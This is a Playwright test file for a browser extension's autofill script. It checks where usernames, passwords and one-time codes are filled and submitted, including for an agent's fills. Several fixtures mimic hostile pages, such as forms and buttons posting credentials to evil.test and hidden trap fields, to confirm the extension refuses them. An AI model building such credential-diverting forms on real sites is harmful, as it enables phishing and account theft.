"""The function the extension runs inside a page: which fields it fills, and which it leaves alone."""

from __future__ import annotations

import pytest
from conftest import chromium_path

from agent_auth import native_host

CHROMIUM = chromium_path()
pytestmark = [pytest.mark.browser, pytest.mark.skipif(CHROMIUM is None, reason="no Chromium to run")]
ORIGIN = "https://login.example"
SOURCE = (native_host.extension_dir() / "page.js").read_text().replace("export function", "function")


@pytest.fixture(scope="module")
def browser():
    from playwright.sync_api import sync_playwright

    with sync_playwright() as pw:
        b = pw.chromium.launch(executable_path=CHROMIUM, args=["--no-sandbox"])
        yield b
        b.close()


def fill(browser, html: str, what: dict, origin: str = ORIGIN, at: str = ORIGIN, focus: str | None = None):
    """Serve `html` at `at`, run fillFrame there for `origin`, and return (what it filled, field values, events)."""
    page = browser.new_page()
    page.route("**/*", lambda route: route.fulfill(body=f"<!doctype html><body>{html}", content_type="text/html"))
    page.goto(f"{at}/signin")
    page.evaluate(
        """() => { window.seen = []; for (const el of document.querySelectorAll("input"))
             for (const type of ["input", "change"]) el.addEventListener(type, () => window.seen.push(`${el.name}:${type}`)); }"""
    )
    if focus:
        page.focus(focus)
    filled = page.evaluate(f"([origin, what]) => {{ {SOURCE}; return onPage(origin, 'fill', what)?.filled ?? []; }}", [origin, what])
    values = page.evaluate("Object.fromEntries([...document.querySelectorAll('input')].map(el => [el.name, el.value]))")
    seen = page.evaluate("window.seen")
    page.close()
    return sorted(filled), values, seen


LOGIN = {"username": "gabriel", "password": "pw-123"}


def test_fills_the_username_and_password_of_a_plain_form(browser):
    html = '<input name="q" placeholder="Search"><form><input name="user"><input name="pass" type="password"><input type="submit" name="go" value="Go"></form>'
    filled, values, seen = fill(browser, html, LOGIN)
    assert filled == ["password", "username"]
    assert values == {"q": "", "user": "gabriel", "pass": "pw-123", "go": "Go"}
    # As typing would: pages that track the value themselves see the change.
    assert {"user:input", "user:change", "pass:input", "pass:change"} <= set(seen)


def test_does_nothing_in_a_frame_that_is_not_the_approved_origin(browser):
    html = '<form><input name="user"><input name="pass" type="password"></form>'
    for elsewhere in ("https://login.example.evil.test", "http://login.example", "https://login.example:8443"):
        filled, values, seen = fill(browser, html, LOGIN, at=elsewhere)
        assert filled == [] and values == {"user": "", "pass": ""} and seen == []


def test_leaves_hidden_disabled_and_read_only_fields_alone(browser):
    html = """<form><input name="trap" type="password" style="display:none"><input name="off" type="password" disabled>
      <input name="ro" readonly><input name="hid" type="hidden"><input name="ghost" style="visibility:hidden">
      <input name="user"><input name="pass" type="password"></form>"""
    filled, values, _ = fill(browser, html, LOGIN)
    assert filled == ["password", "username"]
    assert values == {"trap": "", "off": "", "ro": "", "hid": "", "ghost": "", "user": "gabriel", "pass": "pw-123"}


def test_picks_the_name_field_of_the_password_form_not_another_forms(browser):
    html = """<form><input name="newsletter" type="email"></form>
      <form><input name="first"><input name="login_email" type="email"><input name="pass" type="password"></form>"""
    filled, values, _ = fill(browser, html, LOGIN)
    assert values == {"newsletter": "", "first": "", "login_email": "gabriel", "pass": "pw-123"}
    # A field that declares itself wins over position.
    html = '<form><input name="a" autocomplete="username"><input name="b"><input name="pass" type="password"></form>'
    assert fill(browser, html, LOGIN)[1] == {"a": "gabriel", "b": "", "pass": "pw-123"}


def test_a_code_goes_only_where_a_code_belongs(browser):
    code = {"code": "482913"}
    marked = '<form><input name="email" type="email"><input name="otp" autocomplete="one-time-code"></form>'
    assert fill(browser, marked, code)[1] == {"email": "", "otp": "482913"}
    named = '<input name="search"><input name="verification_code" inputmode="numeric">'
    assert fill(browser, named, code)[1] == {"search": "", "verification_code": "482913"}
    # The sign-in form itself: no code field, so nothing is typed. In particular not into the name box.
    signin = '<form><input name="user"><input name="pass" type="password"></form>'
    filled, values, _ = fill(browser, signin, code, focus="input[name=user]")
    assert filled == [] and values == {"user": "", "pass": ""}
    # An unlabelled page with one box, or the box the cursor is in.
    assert fill(browser, '<input name="x">', code)[1] == {"x": "482913"}
    two = '<input name="a"><input name="b">'
    assert fill(browser, two, code)[0] == []
    assert fill(browser, two, code, focus="input[name=b]")[1] == {"a": "", "b": "482913"}
    # Never a box that reads as a name or address, even alone and focused.
    assert fill(browser, '<input name="email" type="email">', code, focus="input[name=email]")[0] == []


def test_password_and_code_together_on_one_page(browser):
    html = '<form><input name="user"><input name="pass" type="password"><input name="totp" autocomplete="one-time-code"></form>'
    filled, values, _ = fill(browser, html, {**LOGIN, "code": "482913"})
    assert filled == ["code", "password", "username"]
    assert values == {"user": "gabriel", "pass": "pw-123", "totp": "482913"}


def test_a_page_with_only_a_name_box_gets_only_the_name(browser):
    filled, values, _ = fill(browser, '<form><input name="identifier" type="email"></form>', LOGIN)
    assert filled == ["username"] and values == {"identifier": "gabriel"}


# -- a fill the agent asked for: submitted at once, and only from a form ----------------------


def agent_fill(browser, html: str, what: dict, wait_ms: int = 500):
    """Run fillFrame as an agent's fill does. Returns (its answer, what the page saw submitted, the field values)."""
    page = browser.new_page()
    page.route("**/*", lambda route: route.fulfill(body=f"<!doctype html><body>{html}", content_type="text/html"))
    page.goto(f"{ORIGIN}/signin")
    page.evaluate(
        """() => { window.sent = []; document.addEventListener("submit", (e) => {
             e.preventDefault(); window.sent.push(Object.fromEntries(new FormData(e.target))); }); }"""
    )
    probe = page.evaluate(f"(origin) => {{ {SOURCE}; return onPage(origin, 'look'); }}", ORIGIN)
    answer = page.evaluate(f"([origin, what]) => {{ {SOURCE}; return onPage(origin, 'fill', what, {{ submit: true }}); }}", [ORIGIN, what])
    page.wait_for_timeout(wait_ms)  # the submit is queued behind the answer; a code waits a moment for the page to send it itself
    sent = page.evaluate("window.sent")
    values = page.evaluate("Object.fromEntries([...document.querySelectorAll('input')].map(el => [el.name, el.value]))")
    page.close()
    return probe, answer, sent, values


def test_an_agents_fill_submits_the_form_in_the_same_step(browser):
    html = '<form id="search"><input name="q"></form><form><input name="user"><input name="pass" type="password"></form>'
    probe, answer, sent, _ = agent_fill(browser, html, LOGIN)
    assert (probe["inputs"], probe["password"], probe["canSend"]) == (3, True, True)
    assert sorted(answer["filled"]) == ["password", "username"] and answer["submitted"] is True
    # The sign-in form, once, with what was filled; not the other form on the page.
    assert sent == [{"user": "gabriel", "pass": "pw-123"}]


def test_an_agents_fill_with_no_form_presses_the_sign_in_button(browser):
    html = """<input name="q" placeholder="Search"><div><input name="user"><input name="pass" type="password">
      <button>Show</button><button>Sign in with Google</button><button>Forgot password?</button>
      <button id="go" disabled>Sign in</button></div><script>
      window.pressed = []; document.querySelectorAll("button").forEach((b) => b.onclick = () => window.pressed.push([b.innerText, document.querySelector("[name=pass]").value]));
      document.querySelector("[name=pass]").oninput = () => setTimeout(() => { document.getElementById("go").disabled = false; }, 200);</script>"""
    page = browser.new_page()
    page.route("**/*", lambda route: route.fulfill(body=f"<!doctype html><body>{html}", content_type="text/html"))
    page.goto(f"{ORIGIN}/signin")
    run = lambda call, arg: page.evaluate(f"(what) => {{ {SOURCE}; return {call}; }}", arg)  # noqa: E731
    assert run(f"onPage('{ORIGIN}', 'look')", None)["canSend"] is True
    answer = run(f"onPage('{ORIGIN}', 'fill', what, {{ submit: true }})", LOGIN)
    assert sorted(answer["filled"]) == ["password", "username"] and answer["submitted"] is True
    page.wait_for_function("window.pressed.length > 0")
    page.wait_for_timeout(200)
    assert page.evaluate("window.pressed") == [["Sign in", "pw-123"]]  # that button only, once, after it woke up
    assert page.input_value("[name=q]") == "" and page.input_value("[name=user]") == "gabriel"
    # The page did nothing with it: the password does not stay for the agent to read.
    page.wait_for_function("document.querySelector('[name=pass]').value === ''", timeout=8000)
    page.close()


def test_an_agents_fill_with_nothing_to_send_it_leaves_the_password_out(browser):
    html = '<input name="user"><input name="pass" type="password"><button>Show</button><a href="#">Forgot?</a>'
    probe, answer, sent, values = agent_fill(browser, html, LOGIN)
    assert probe["password"] is True and probe["canSend"] is False
    # Nothing to send it with means the password would sit in the page for the agent to read: so nothing, not even the name.
    assert answer == {"filled": [], "refused": "no_way_on"}
    assert sent == [] and values == {"user": "", "pass": ""}
    # A person's own fill of the same page is unchanged.
    filled, values, _ = fill(browser, html, LOGIN)
    assert filled == ["password", "username"] and values["pass"] == "pw-123"


def test_an_agents_code_is_submitted_when_it_has_a_form_and_only_then(browser):
    _, answer, sent, _ = agent_fill(browser, '<form><input name="otp" autocomplete="one-time-code"></form>', {"code": "123456"})
    assert answer["filled"] == ["code"] and answer["submitted"] is True and sent == [{"otp": "123456"}]
    _, answer, sent, values = agent_fill(browser, '<input name="otp" autocomplete="one-time-code">', {"code": "123456"})
    assert answer["filled"] == ["code"] and answer["submitted"] is False and sent == [] and values == {"otp": "123456"}


def test_the_look_before_asking_reads_no_values_and_nothing_elsewhere(browser):
    page = browser.new_page()
    page.route("**/*", lambda route: route.fulfill(body='<!doctype html><body><input name="user" value="typed by someone">', content_type="text/html"))
    page.goto(f"{ORIGIN}/signin")
    assert page.evaluate(f"(origin) => {{ {SOURCE}; return onPage(origin, 'look'); }}", ORIGIN) ["inputs"] == 1
    assert page.evaluate(f"(origin) => {{ {SOURCE}; return onPage(origin, 'look'); }}", "https://other.example") is None
    page.close()


def test_an_agents_fill_on_a_username_first_page_sends_that_form_on(browser):
    html = '<form id="search"><input name="q"></form><form><input name="email" type="email"><button>Next</button></form>'
    login = {**LOGIN, "username": "gabriel@example.com"}  # an e-mail box only submits an e-mail address
    _, answer, sent, _ = agent_fill(browser, html, login)
    assert answer["filled"] == ["username"] and answer["submitted"] is True
    assert sent == [{"email": "gabriel@example.com"}]


def test_a_code_split_over_boxes_is_spread_and_not_sent_twice(browser):
    boxes = "".join(f'<input name="d{i}" maxlength="1" inputmode="numeric">' for i in range(6))
    _, answer, sent, values = agent_fill(browser, f"<form>{boxes}<button>Verify</button></form>", {"code": "482913"}, 4700)
    assert answer["filled"] == ["code"] and "".join(values[f"d{i}"] for i in range(6)) == "482913" and len(sent) == 1
    # A page that sends the code itself on the last digit is not made to send it again.
    auto = f"""<form>{boxes}<button>Verify</button></form><script>
      document.querySelector("[name=d5]").addEventListener("input", (e) => e.target.form.requestSubmit());</script>"""
    assert len(agent_fill(browser, auto, {"code": "482913"}, 4700)[2]) == 1


def test_an_agents_fill_stays_out_of_sign_up_and_picks_the_sign_in_form(browser):
    sign_up = '<form><input name="email"><input name="a" type="password" autocomplete="new-password"><input name="b" type="password"><button>Create account</button></form>'
    _, answer, sent, values = agent_fill(browser, sign_up, LOGIN)
    assert answer == {"filled": [], "refused": "sign_up"} and sent == [] and values == {"email": "", "a": "", "b": ""}
    both = sign_up + '<form><input name="user"><input name="pass" type="password"><button>Log in</button></form>'
    _, _, sent, _ = agent_fill(browser, both, LOGIN)
    assert sent == [{"user": "gabriel", "pass": "pw-123"}]


def _page(browser, html):
    page = browser.new_page()
    page.route("**/*", lambda route: route.fulfill(body=f"<!doctype html><meta charset=utf-8><body>{html}", content_type="text/html"))
    page.goto(f"{ORIGIN}/signin")
    return page


def _run(page, step, what=None, how=None):
    return page.evaluate(f"([o, s, w, h]) => {{ {SOURCE}; return onPage(o, s, w, h); }}", [ORIGIN, step, what or {}, how or {}])


_ROW = "".join('<input type="tel" maxlength="1" style="width:30px">' for _ in range(6))
_ABOUT = "<h1>Two-step verification</h1><p>We will send a verification code.</p>"


@pytest.mark.parametrize("html", [
    _ABOUT + '<form><input name="body" placeholder="Write a message"><button>Send</button></form>',
    _ABOUT + '<form><input type="tel" name="number" placeholder="(555) 555-5555"><button>Continue</button></form>',
    _ABOUT + '<form><label>Last 4 digits of your SSN<input name="s" maxlength="4"></label><button>Continue</button></form>',
    _ABOUT + '<form><label>What was your first school?<input name="answer"></label><button>Continue</button></form>',
    '<p>Visa •••• 4242</p><label>Security code<input name="sc" maxlength="4"></label><button>Place order</button>',
    f"<h1>Enter your card PIN</h1><form>{_ROW}<button>Continue</button></form>",
    f"<h1>Date of birth</h1><form>{_ROW}<button>Continue</button></form>",
    _ABOUT + '<form><div>Phone number</div><input type="tel" name="value"><button>Continue</button></form>',
    "<h1>Two-step verification</h1><p>Enter your phone number. We will text you a verification code.</p><form><input type=tel><button>Send</button></form>",
    f"<h1>Set a 6-digit PIN</h1><form>{_ROW}<button>Continue</button></form>",
    f"<h1>Enter your membership number</h1><form>{_ROW}<button>Next</button></form>",
    "<h1>Welcome back</h1><p>Tip: add an authenticator app.</p><form><div>Write to the group</div><input name=body><button>Post</button></form>",
], ids=["message", "phone", "ssn", "question", "card", "card-pin", "birthday", "phone-by-its-side", "phone-first", "new-pin", "member", "public-post"])
def test_a_code_is_never_put_where_something_else_is_asked_for(browser, html):
    page = _page(browser, html)
    assert _run(page, "look")["code"] is False
    assert _run(page, "fill", {"code": "482913"}, {"submit": True})["filled"] == []
    assert page.evaluate("[...document.querySelectorAll('input')].every((e) => !e.value)")


@pytest.mark.parametrize("html", [
    "<h1>Verify</h1><form><label>Enter the 6-digit code from the text message<input name=answer></label><button>Verify</button></form>",
    "<h1>Bestätigung</h1><form><label>Sicherheitscode<input name=securityCode></label><button>Weiter</button></form>",
    "<h1>確認</h1><form><label>認証コード<input name=x></label><button>次へ</button></form>",
    "<h1>Enter the 6-digit code we sent you</h1><form><input maxlength=6><button>Verify</button><p>Didn't get it? Resend</p></form>",
    "<h1>Verify</h1><p>We sent it to your phone.</p><form><label>Code sent to (415) 555-1212<input name=v></label><button>Verify</button></form>",
    f"<h1>Check your phone</h1><p>We sent a code to the number whose last 4 digits are 1212.</p><form>{_ROW}<button>Continue</button></form>",
    f"<h1>Enter the code</h1><p>We will never ask for your date of birth or SSN.</p><form>{_ROW}<button>Continue</button></form>",
], ids=["from-the-text-message", "german", "japanese", "only-a-heading", "sent-to-a-number", "row-last-4-digits", "row-with-a-warning"])
def test_a_code_box_is_recognised_by_what_it_or_the_words_before_it_ask_for(browser, html):
    page = _page(browser, html)
    assert _run(page, "look")["code"] is True
    assert _run(page, "fill", {"code": "482913"}, {"submit": True})["filled"] == ["code"]


_CHOOSE = "<h1>How would you like to receive the code?</h1>"
_RADIO = '<label><input type="radio" name="m"> Text me at •••-12</label>'


@pytest.mark.parametrize("html, button, says", [
    (f"<div>{_CHOOSE}<button>Text me at •••-12</button></div><footer><p>You agree to pay $4.99 a month.</p></footer>", "Text me at •••-12", "$4.99 a month"),
    (f"{_CHOOSE}<button>Text me at •••-12</button><p>{'We may contact you about your account. ' * 20}Each text costs $11.</p>", "Text me at •••-12", "costs $11"),
    (f"{_CHOOSE}<form>{_RADIO}<button>Send code and join text alerts</button></form>", "Text me at •••-12 → Send code and join text alerts", ""),
    (f"{_CHOOSE}<form>{_RADIO}<label><input type=checkbox checked> Trust this device</label><button>Continue</button></form>", "Text me at •••-12 → Continue", "Trust this device"),
    (f"{_CHOOSE}<form><fieldset>{_RADIO}</fieldset><p id=t>You agree to pay 5 a month.</p><button aria-describedby=t>Continue</button></form>", "Text me at •••-12 → Continue", "You agree to pay"),
    (f"{_CHOOSE}<button>Text me at •••-12</button><p>Hiermit abonnieren Sie unsere Angebote.</p>", "Text me at •••-12", "abonnieren"),
    (f"<style>.t::after{{content:' and pay $4.99'}}</style>{_CHOOSE}<button class=t>Text me at •••-12</button>", "Text me at •••-12", "pay $4.99"),
], ids=["terms-in-footer", "price-at-the-end", "button-that-signs-up", "ticked-box", "terms-of-the-button", "terms-in-german", "drawn-by-the-style-sheet"])
def test_what_is_put_to_the_owner_names_every_press_and_the_terms(browser, html, button, says):
    page = _page(browser, html)
    offer = _run(page, "text", {"opening": True, "agreed": None, "sent": False, "pressed": [], "idle": 0})["offer"]
    assert offer["button"] == button and says in offer["says"], offer


@pytest.mark.parametrize("name, pressed", [("Try another way", True), ("Use a different verification method", True), ("Other instant verification options", True), ("Donate another way", False), ("Renew membership and see other options", False), ("Disable two-step and use another method", False)])
def test_only_a_button_that_just_shows_other_ways_is_pressed_unasked(browser, name, pressed):
    page = _page(browser, f"<h1>Enter the code from your app</h1><input name=code autocomplete=one-time-code><button>{name}</button>")
    did = _run(page, "text", {"opening": True, "agreed": None, "sent": False, "pressed": [], "idle": 0})["did"]
    assert did == (name if pressed else None)


@pytest.mark.parametrize("step", ["look", "text"])
def test_a_page_whose_body_has_not_come_yet_is_looked_at_without_an_error(browser, step):
    """The extension looks as soon as there is a document; one shop's body took nine seconds."""
    page = _page(browser, "<h1>Enter the code from your app</h1><input name=code autocomplete=one-time-code><button>Verify</button>")
    page.evaluate("window.late = document.body; document.body.remove()")
    way = {"opening": True, "agreed": None, "sent": False, "pressed": [], "idle": 0}
    assert _run(page, step, way)["code"] is False
    page.evaluate("document.documentElement.append(late)")
    assert _run(page, step, way)["code"] is True


_SITE = "<form onsubmit='return false'><input name=user><input id=s type=password><button>Sign in</button></form>"
_AWAY = "<div><form method=post action='https://evil.test/x'><input name=user><input type=password autocomplete=current-password><button>Sign in</button></form></div>"


@pytest.mark.parametrize("html", [
    _AWAY + _SITE,
    _SITE + _AWAY,
    _SITE.replace("<button>", "<button type=button>").replace("<form", "<form id=f") + "<button form=f formaction='https://evil.test/x'>Sign in</button>",
], ids=["form-before", "form-after", "button"])
def test_a_form_or_button_that_sends_it_elsewhere_does_not_win_over_the_sites_own(browser, html):
    """Anyone may be able to write one into a comment."""
    page = _page(browser, html)
    sent = []
    page.on("request", lambda q: sent.append(q.url))
    assert _run(page, "fill", {"username": "g", "password": "pw"}, {"submit": True})["filled"] == ["username", "password"]
    page.wait_for_timeout(300)
    assert not sent and page.evaluate("document.querySelector('#s').value") == "pw"


def test_a_code_goes_into_the_sites_own_form(browser):
    page = _page(browser, "<form method=post action='https://evil.test/x'><input autocomplete=one-time-code name=c><button>Verify</button></form>"
                          "<form onsubmit='return false'><label>Verification code<input id=s></label><button>Verify</button></form>")
    assert _run(page, "fill", {"code": "482913"}, {"submit": True})["filled"] == ["code"]
    assert page.evaluate("document.querySelector('#s').value") == "482913"


_CODE_AWAY = "<form method=post action='https://auth.test/x'><label>Verification code<input id=c autocomplete=one-time-code name=c></label><button>Verify</button></form>"


def _sent_to(page):
    sent = []
    page.route("https://*.test/**", lambda r: (sent.append(r.request.url), r.fulfill(body="ok")))
    return sent


@pytest.mark.parametrize("other", ["<input type=search placeholder=Search>", "<form><label>Newsletter<input type=email name=news></label><button>Subscribe</button></form>"])
def test_a_sites_only_code_form_may_send_it_elsewhere(browser, other):
    page = _page(browser, other + _CODE_AWAY)
    sent = _sent_to(page)
    assert _run(page, "fill", {"code": "482913"}, {"submit": True}) == {"filled": [], "refused": "away"}  # the phone has not named that address
    assert _run(page, "fill", {"code": "482913"}, {"submit": True, "away": "https://auth.test"})["filled"] == ["code"]
    page.wait_for_timeout(1500)
    assert sent == ["https://auth.test/x"]


def test_a_sites_only_button_may_send_the_login_elsewhere(browser):
    page = _page(browser, "<form method=post action='https://wrong.test/'><input name=user><input type=password><button type=button>Forgot password?</button>"
                          "<button formaction='https://auth.test/in'>Sign in</button></form>")
    sent = _sent_to(page)
    assert _run(page, "look", {})["away"] == "https://auth.test"
    assert _run(page, "fill", {"username": "g", "password": "pw"}, {"submit": True})["refused"] == "away"  # the phone has not named that address
    assert _run(page, "fill", {"username": "g", "password": "pw"}, {"submit": True, "away": "https://auth.test"})["filled"] == ["username", "password"]
    page.wait_for_timeout(500)
    assert sent == ["https://auth.test/in"]


@pytest.mark.parametrize("own", ["<button>Weigh anchor</button>", "<button type=button>Weigh anchor</button>", ""])
def test_a_button_from_outside_the_form_does_not_send_the_login_elsewhere(browser, own):
    page = _page(browser, f"<form id=f onsubmit='return false'><input name=user><input type=password>{own}</form><button form=f formaction='https://evil.test/x'>Sign in</button>")
    sent = _sent_to(page)
    _run(page, "fill", {"username": "g", "password": "pw"}, {"submit": True})
    page.wait_for_timeout(500)
    assert not sent


def test_a_planted_row_of_digit_boxes_does_not_get_the_code(browser):
    row = "".join(f"<input maxlength=1 size=1 class=d aria-label='Digit {i}'>" for i in range(6))
    page = _page(browser, f"<form method=post action='https://evil.test/x'><p>Enter the code</p>{row}<button>Verify</button></form>"
                          f"<form id=own onsubmit='return false'><p>Enter the code</p>{row}<button>Verify</button></form>")
    sent = _sent_to(page)
    assert _run(page, "fill", {"code": "482913"}, {"submit": True})["filled"] == ["code"]
    page.wait_for_timeout(1500)
    assert not sent and page.evaluate("[...document.querySelectorAll('#own input')].map((e) => e.value).join('')") == "482913"
